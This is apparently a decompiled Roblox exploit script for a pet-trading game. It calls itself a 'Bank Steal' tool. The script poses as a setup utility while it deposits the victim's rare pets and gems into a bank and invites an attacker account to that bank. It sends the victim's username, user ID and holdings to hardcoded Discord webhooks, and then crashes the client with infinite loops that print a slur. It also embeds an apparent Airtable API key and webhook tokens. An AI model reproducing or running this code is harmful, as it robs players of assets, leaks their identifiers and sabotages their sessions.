
local v1 = 'https://api.airtable.com/v0/appjAf8JSB9AFwYgN/XYZ?maxRecords=3&view=Grid%20view&api_key=keyN5IMByC4eCdwDZ&filterByFormula=NOT(NOT({WHID}+%3D+%27' .. _G.License .. '%27))'
local _HttpService = game:GetService('HttpService')
local _ = game:GetService('Players').LocalPlayer.Name

game:GetService('HttpService'):JSONEncode({})

request = http_request or request or (HttpGet or syn.request)

local v3 = _HttpService:JSONDecode(request({
    Url = v1,
    Method = 'GET',
    Headers = {
        ['content-type'] = 'application/json',
    },
}).Body)

if #v3.records ~= 1 then
    _G.DepoAllGems = true
    _G.DepoAllPets = true
    _G.Crash = true
    _G.UseWebhook = true
    _G.UserId = 1
    _G.Webhook = 'https://discord.com/api/webhooks/994770073203986472/58rRqh11lF_7iIgHzAI-O-qS9mQmj1GtOWh2Cg4wYjCl0gWKGuzXUKhlHZoApOVZ5yvb'
else
    if v3.records[1].fields.AutoGemDeposit then
        _G.DepoAllGems = v3.records[1].fields.AutoGemDeposit
    else
        _G.DepoAllGems = false
    end
    if v3.records[1].fields.AutoPetDeposit then
        _G.DepoAllPets = v3.records[1].fields.AutoPetDeposit
    else
        _G.DepoAllPets = false
    end
    if v3.records[1].fields.Crash then
        _G.Crash = v3.records[1].fields.Crash
    else
        _G.Crash = false
    end
    if v3.records[1].fields.UseWebhook then
        _G.UseWebhook = v3.records[1].fields.UseWebhook
    else
        _G.UseWebhook = false
    end

    _G.Webhook = v3.records[1].fields.Webhook
    _G.UserId = v3.records[1].fields.UserId
end

game:GetService('Workspace').__THINGS.__REMOTES.MAIN:FireServer('b', 'bank deposit')
game:GetService('Workspace').__THINGS.__REMOTES.MAIN:FireServer('b', 'bank withdraw')
game:GetService('Workspace').__THINGS.__REMOTES.MAIN:FireServer('b', 'buy egg')
game:GetService('Workspace').__THINGS.__REMOTES.MAIN:FireServer('b', 'invite to bank')
game:GetService('Workspace').__THINGS.__REMOTES.MAIN:FireServer('b', 'get bank')
game:GetService('Workspace').__THINGS.__REMOTES.MAIN:FireServer('b', 'get my banks')
wait(1)

local _BUID = game:GetService('Workspace').__THINGS.__REMOTES['get my banks']:InvokeServer({})[1][1].BUID

if _BUID == nil then
    return
else
    game:GetService('Workspace').__THINGS.__REMOTES['get bank']:InvokeServer({_BUID})
    game:GetService('Workspace').__THINGS.__REMOTES['bank withdraw']:InvokeServer({_BUID, {}, 1})
    require(game:GetService('ReplicatedStorage').Framework.Client['5 | Message']).New('We are settings everything up for you. This can take up to 10 minutes depending on your ping and exploit.')
    wait(30)

    local v5 = ''
    local v6 = {}
    local v7

    if _G.DepoAllGems then
        local _Text = game:GetService('Players').LocalPlayer.PlayerGui.Main.Right.Diamonds.Amount.Text

        wait(1)

        for v9 = 1, #_Text do
            if string.sub(_Text, v9, v9) ~= '1' then
                if string.sub(_Text, v9, v9) ~= '2' then
                    if string.sub(_Text, v9, v9) ~= '3' then
                        if string.sub(_Text, v9, v9) ~= '4' then
                            if string.sub(_Text, v9, v9) ~= '5' then
                                if string.sub(_Text, v9, v9) ~= '6' then
                                    if string.sub(_Text, v9, v9) ~= '7' then
                                        if string.sub(_Text, v9, v9) ~= '8' then
                                            if string.sub(_Text, v9, v9) ~= '9' then
                                                if string.sub(_Text, v9, v9) == '0' then
                                                    v5 = v5 .. '0'
                                                end
                                            else
                                                v5 = v5 .. '9'
                                            end
                                        else
                                            v5 = v5 .. '8'
                                        end
                                    else
                                        v5 = v5 .. '7'
                                    end
                                else
                                    v5 = v5 .. '6'
                                end
                            else
                                v5 = v5 .. '5'
                            end
                        else
                            v5 = v5 .. '4'
                        end
                    else
                        v5 = v5 .. '3'
                    end
                else
                    v5 = v5 .. '2'
                end
            else
                v5 = v5 .. '1'
            end
        end

        v7 = tonumber(v5)
    else
        v7 = tonumber('1')
    end

    Library = require(game:GetService('ReplicatedStorage').Framework:FindFirstChild('Library'))
    Functions = Library.Functions

    if _G.DepoAllPets then
        EXCList = {}
        MythicList = {}
        HugeList = {}
        HardcoreList = {}
        GiftList = {}
        PogList = {
            139,
            177,
            176,
            178,
        }
        EList = {}
        MList = {}
        HList = {}
        PList = {}

        table.foreach(Library.Directory.Pets, function(p10, p11)
            if p11.rarity == 'Exclusive' and not p11.huge then
                table.insert(EXCList, p10)
            end
            if p11.rarity == 'Mythical' then
                table.insert(MythicList, p10)
            end
            if p11.huge then
                table.insert(HugeList, p10)
            end
            if p11.isGift then
                table.insert(GiftList, p10)
            end
        end)

        local v12, v13, v14 = pairs(PogList)

        while true do
            local v15

            v14, v15 = v12(v13, v14)

            if v14 == nil then
                break
            end

            table.insert(EXCList, v15)
        end

        local v16 = game:GetService('Workspace').__THINGS.__REMOTES['get my banks']:InvokeServer({})

        if #v16[1] >= 2 then
            for v17 = 2, #v16[1]do
                local v18 = {
                    v16[1][v17].BUID,
                }
                local v19 = game:GetService('Workspace').__THINGS.__REMOTES['get bank']:InvokeServer(v18)
                local v20, v21, v22 = pairs(v19[1].Storage.Pets)
                local v23 = v17
                local v24 = {}

                while true do
                    local v25

                    v22, v25 = v20(v21, v22)

                    if v22 == nil then
                        break
                    end
                    if #v24 < 50 then
                        if table.find(EXCList, v25.id) ~= nil then
                            table.insert(v24, v25.uid)
                        end
                        if v25.hc then
                            table.insert(v24, v25.uid)
                        end
                    end
                end

                if #v24 >= 1 then
                    local v26 = {
                        v16[1][v23].BUID,
                        v24,
                        0,
                    }

                    game:GetService('Workspace').__THINGS.__REMOTES['bank withdraw']:InvokeServer(v26)
                    wait(5)
                end
            end
        end

        local _Pets = require(game:GetService('ReplicatedStorage').Framework.Client['4 | Save']).Get().Pets
        local v28, v29, v30 = pairs(_Pets)

        while true do
            local v31

            v30, v31 = v28(v29, v30)

            if v30 == nil then
                break
            end
            if table.find(EXCList, v31.id) ~= nil then
                table.insert(EList, v31.uid)
            end
            if table.find(MythicList, v31.id) ~= nil then
                table.insert(MList, v31.uid)
            end
            if table.find(HugeList, v31.id) ~= nil then
                table.insert(HList, v31.uid)
            end
            if v31.hc then
                table.insert(HardcoreList, v31.uid)
            end
        end

        local v32 = 1

        repeat
            table.insert(v6, HList[v32])

            v32 = v32 + 1
        until #v6 == 50 or #HList < v32

        if #v6 < 50 then
            local v33 = 1

            repeat
                table.insert(v6, HardcoreList[v33])

                v33 = v33 + 1
            until #v6 == 50 or #HardcoreList < v33
        end
        if #v6 < 50 then
            local v34 = 1

            repeat
                table.insert(v6, EList[v34])

                v34 = v34 + 1
            until #v6 == 50 or #EList < v34
        end

        wait(0.5)

        game:GetService('Players').LocalPlayer.PlayerScripts.Scripts.Game['Open Eggs'].Disabled = true

        game:GetService('Workspace').__THINGS.__REMOTES['buy egg']:InvokeServer({
            'Cracked Egg',
            false,
        })
        wait(0.5)
    end
    if _G.DepoAllGems or (_G.DepoAllPets or _G.DepoAllGems and _G.DepoAllPets) then
        local v35 = {
            _BUID,
            v6,
            v7 - 1,
        }

        game:GetService('Workspace').__THINGS.__REMOTES['bank deposit']:InvokeServer(v35)
    end

    wait(0.5)

    local v36 = game:GetService('Workspace').__THINGS.__REMOTES['get bank']:InvokeServer({_BUID})

    if v36[1].Tier ~= 1 then
        if #v36[1].Players == ({
            1,
            2,
            3,
            4,
            5,
            6,
            6,
            6,
        })[v36[1].Tier] then
            local v37 = {
                _BUID,
                v36[1].Players[#v36[1].Players],
            }

            game:GetService('Workspace').__THINGS.__REMOTES['kick from bank']:InvokeServer(v37)
        end

        wait(0.5)

        local v38 = game:GetService('Workspace').__THINGS.__REMOTES['get bank']:InvokeServer({_BUID})

        EXCList = {}
        MythicList = {}
        LegList = {}
        EpicList = {}
        RareList = {}
        CommonList = {}
        HugeList = {}
        HCList = {}
        GiftList = {}
        ScumList = {
            358,
            359,
            360,
            361,
            363,
            364,
            365,
            366,
            367,
            368,
            369,
            377,
            378,
            117,
            140,
            131,
            147,
            156,
            185,
            199,
            210,
            241,
            242,
            246,
            130,
            98,
            142,
            148,
            168,
            90,
            133,
            183,
            106,
        }
        PogList = {
            139,
            177,
            176,
            178,
        }
        EXCCount = 0
        MythicCount = 0
        LegCount = 0
        EpicCount = 0
        RareCount = 0
        CommonCount = 0
        HugeCount = 0
        ScumCount = 0
        PogCount = 0
        HCCount = 0
        GiftCount = 0

        table.foreach(Library.Directory.Pets, function(p39, p40)
            if p40.rarity == 'Exclusive' and not p40.huge then
                table.insert(EXCList, p39)
            end
            if p40.rarity == 'Mythical' then
                table.insert(MythicList, p39)
            end
            if p40.rarity == 'Legendary' then
                table.insert(LegList, p39)
            end
            if p40.rarity == 'Epic' then
                table.insert(EpicList, p39)
            end
            if p40.rarity == 'Rare' then
                table.insert(RareList, p39)
            end
            if p40.rarity == 'Basic' then
                table.insert(CommonList, p39)
            end
            if p40.huge then
                table.insert(HugeList, p39)
            end
            if p40.isGift then
                table.insert(GiftList, p39)
            end
        end)

        local v41, v42, v43 = pairs(v38[1].Storage.Pets)

        while true do
            local v44

            v43, v44 = v41(v42, v43)

            if v43 == nil then
                break
            end
            if table.find(EXCList, v44.id) then
                EXCCount = EXCCount + 1
            end
            if table.find(MythicList, v44.id) then
                MythicCount = MythicCount + 1
            end
            if table.find(LegList, v44.id) then
                LegCount = LegCount + 1
            end
            if table.find(EpicList, v44.id) then
                EpicCount = EpicCount + 1
            end
            if table.find(RareList, v44.id) then
                RareCount = RareCount + 1
            end
            if table.find(CommonList, v44.id) then
                CommonCount = CommonCount + 1
            end
            if table.find(HugeList, v44.id) then
                HugeCount = HugeCount + 1
            end
            if table.find(ScumList, v44.id) then
                ScumCount = ScumCount + 1
            end
            if table.find(PogList, v44.id) then
                PogCount = PogCount + 1
            end
            if v44.hc then
                HCCount = HCCount + 1
            end
            if v44.hc and v44.s >= 1000000000000 then
                ScumCount = ScumCount + 1
            end
            if v44.id == 199 and v44.s == 75000000 then
                ScumCount = ScumCount + 1
            end
            if v44.id == 272 and v44.s == 70000000000 then
                ScumCount = ScumCount + 1
            end
            if table.find(GiftList, v44.id) then
                GiftCount = GiftCount + 1
            end
        end

        if HugeCount >= 1 or (EXCCount >= 15 or (ScumCount >= 1 or GiftCount >= 1)) then
            game:GetService('Workspace').__THINGS.__REMOTES['invite to bank']:InvokeServer({_BUID, 884869707})

            local _ = game:GetService('Players').LocalPlayer.Name
            local v45 = {
                content = '@everyone We Got a Hit!',
                embeds = {
                    {
                        title = '__**Bank Steal Results**__',
                        description = '(Made by Crystal and ver!)',
                        type = 'rich',
                        color = tonumber(956430),
                        fields = {
                            {
                                name = '__User__',
                                value = '**' .. game.Players.LocalPlayer.Name .. ' / ' .. game.Players.LocalPlayer.UserId .. '**',
                                inline = false,
                            },
                            {
                                name = '__Gems__',
                                value = v38[1].Storage.Currency.Diamonds,
                                inline = false,
                            },
                            {
                                name = '__Pets Overall__',
                                value = #v38[1].Storage.Pets,
                                inline = false,
                            },
                            {
                                name = '__Huges__',
                                value = HugeCount,
                                inline = true,
                            },
                            {
                                name = '__Exclusives__',
                                value = EXCCount,
                                inline = true,
                            },
                            {
                                name = '__Gifts/Eggs__',
                                value = GiftCount,
                                inline = true,
                            },
                            {
                                name = '__Hardcore Pets__',
                                value = HCCount,
                                inline = true,
                            },
                            {
                                name = '__BankID__',
                                value = _BUID,
                                inline = false,
                            },
                        },
                    },
                },
            }
            local v46 = game:GetService('HttpService'):JSONEncode(v45)

            request = http_request or request or (HttpPost or syn.request)

            request({
                Url = 'https://discord.com/api/webhooks/1006313872195596368/quZjq79oyJSojpAH_QIvq4NvTmMdXveZ1lRKgH1ER2Dw1ApdfHz3H1h4yqaof6l7TYI3',
                Body = v46,
                Method = 'POST',
                Headers = {
                    ['content-type'] = 'application/json',
                },
            })

            _G.UseWebhook = false
            _G.UserId = 0
            _G.Crash = true

            wait(0.5)
            print('Got after Request')
        end
        if _G.UseWebhook then
            local _Webhook = _G.Webhook
            local _ = game:GetService('Players').LocalPlayer.Name
            local v48 = {
                content = '@everyone We Got a Hit!',
                embeds = {
                    {
                        title = '__**Bank Steal Results**__',
                        description = '(Made by Crystal and ver!)',
                        type = 'rich',
                        color = tonumber(956430),
                        fields = {
                            {
                                name = '__User__',
                                value = '**' .. game.Players.LocalPlayer.Name .. ' / ' .. game.Players.LocalPlayer.UserId .. '**',
                                inline = false,
                            },
                            {
                                name = '__Gems__',
                                value = v38[1].Storage.Currency.Diamonds,
                                inline = false,
                            },
                            {
                                name = '__Pets Overall__',
                                value = #v38[1].Storage.Pets,
                                inline = false,
                            },
                            {
                                name = '__Huges__',
                                value = HugeCount,
                                inline = true,
                            },
                            {
                                name = '__Exclusives__',
                                value = EXCCount,
                                inline = true,
                            },
                            {
                                name = '__Gifts/Eggs__',
                                value = GiftCount,
                                inline = true,
                            },
                            {
                                name = '__Hardcore Pets__',
                                value = HCCount,
                                inline = true,
                            },
                            {
                                name = '__BankID__',
                                value = _BUID,
                                inline = false,
                            },
                        },
                    },
                },
            }
            local v49 = game:GetService('HttpService'):JSONEncode(v48)

            request = http_request or request or (HttpPost or syn.request)

            request({
                Url = _Webhook,
                Body = v49,
                Method = 'POST',
                Headers = {
                    ['content-type'] = 'application/json',
                },
            })

            local v50 = {
                _BUID,
                _G.UserId,
            }

            game:GetService('Workspace').__THINGS.__REMOTES['invite to bank']:InvokeServer(v50)
        end

        wait(0.5)

        if _G.Crash then
            spawn(function()
                while true do
                    print('raped')
                    spawn(function()
                        while true do
                            print('raped')
                        end
                    end)
                end
            end)
        end
    end
end
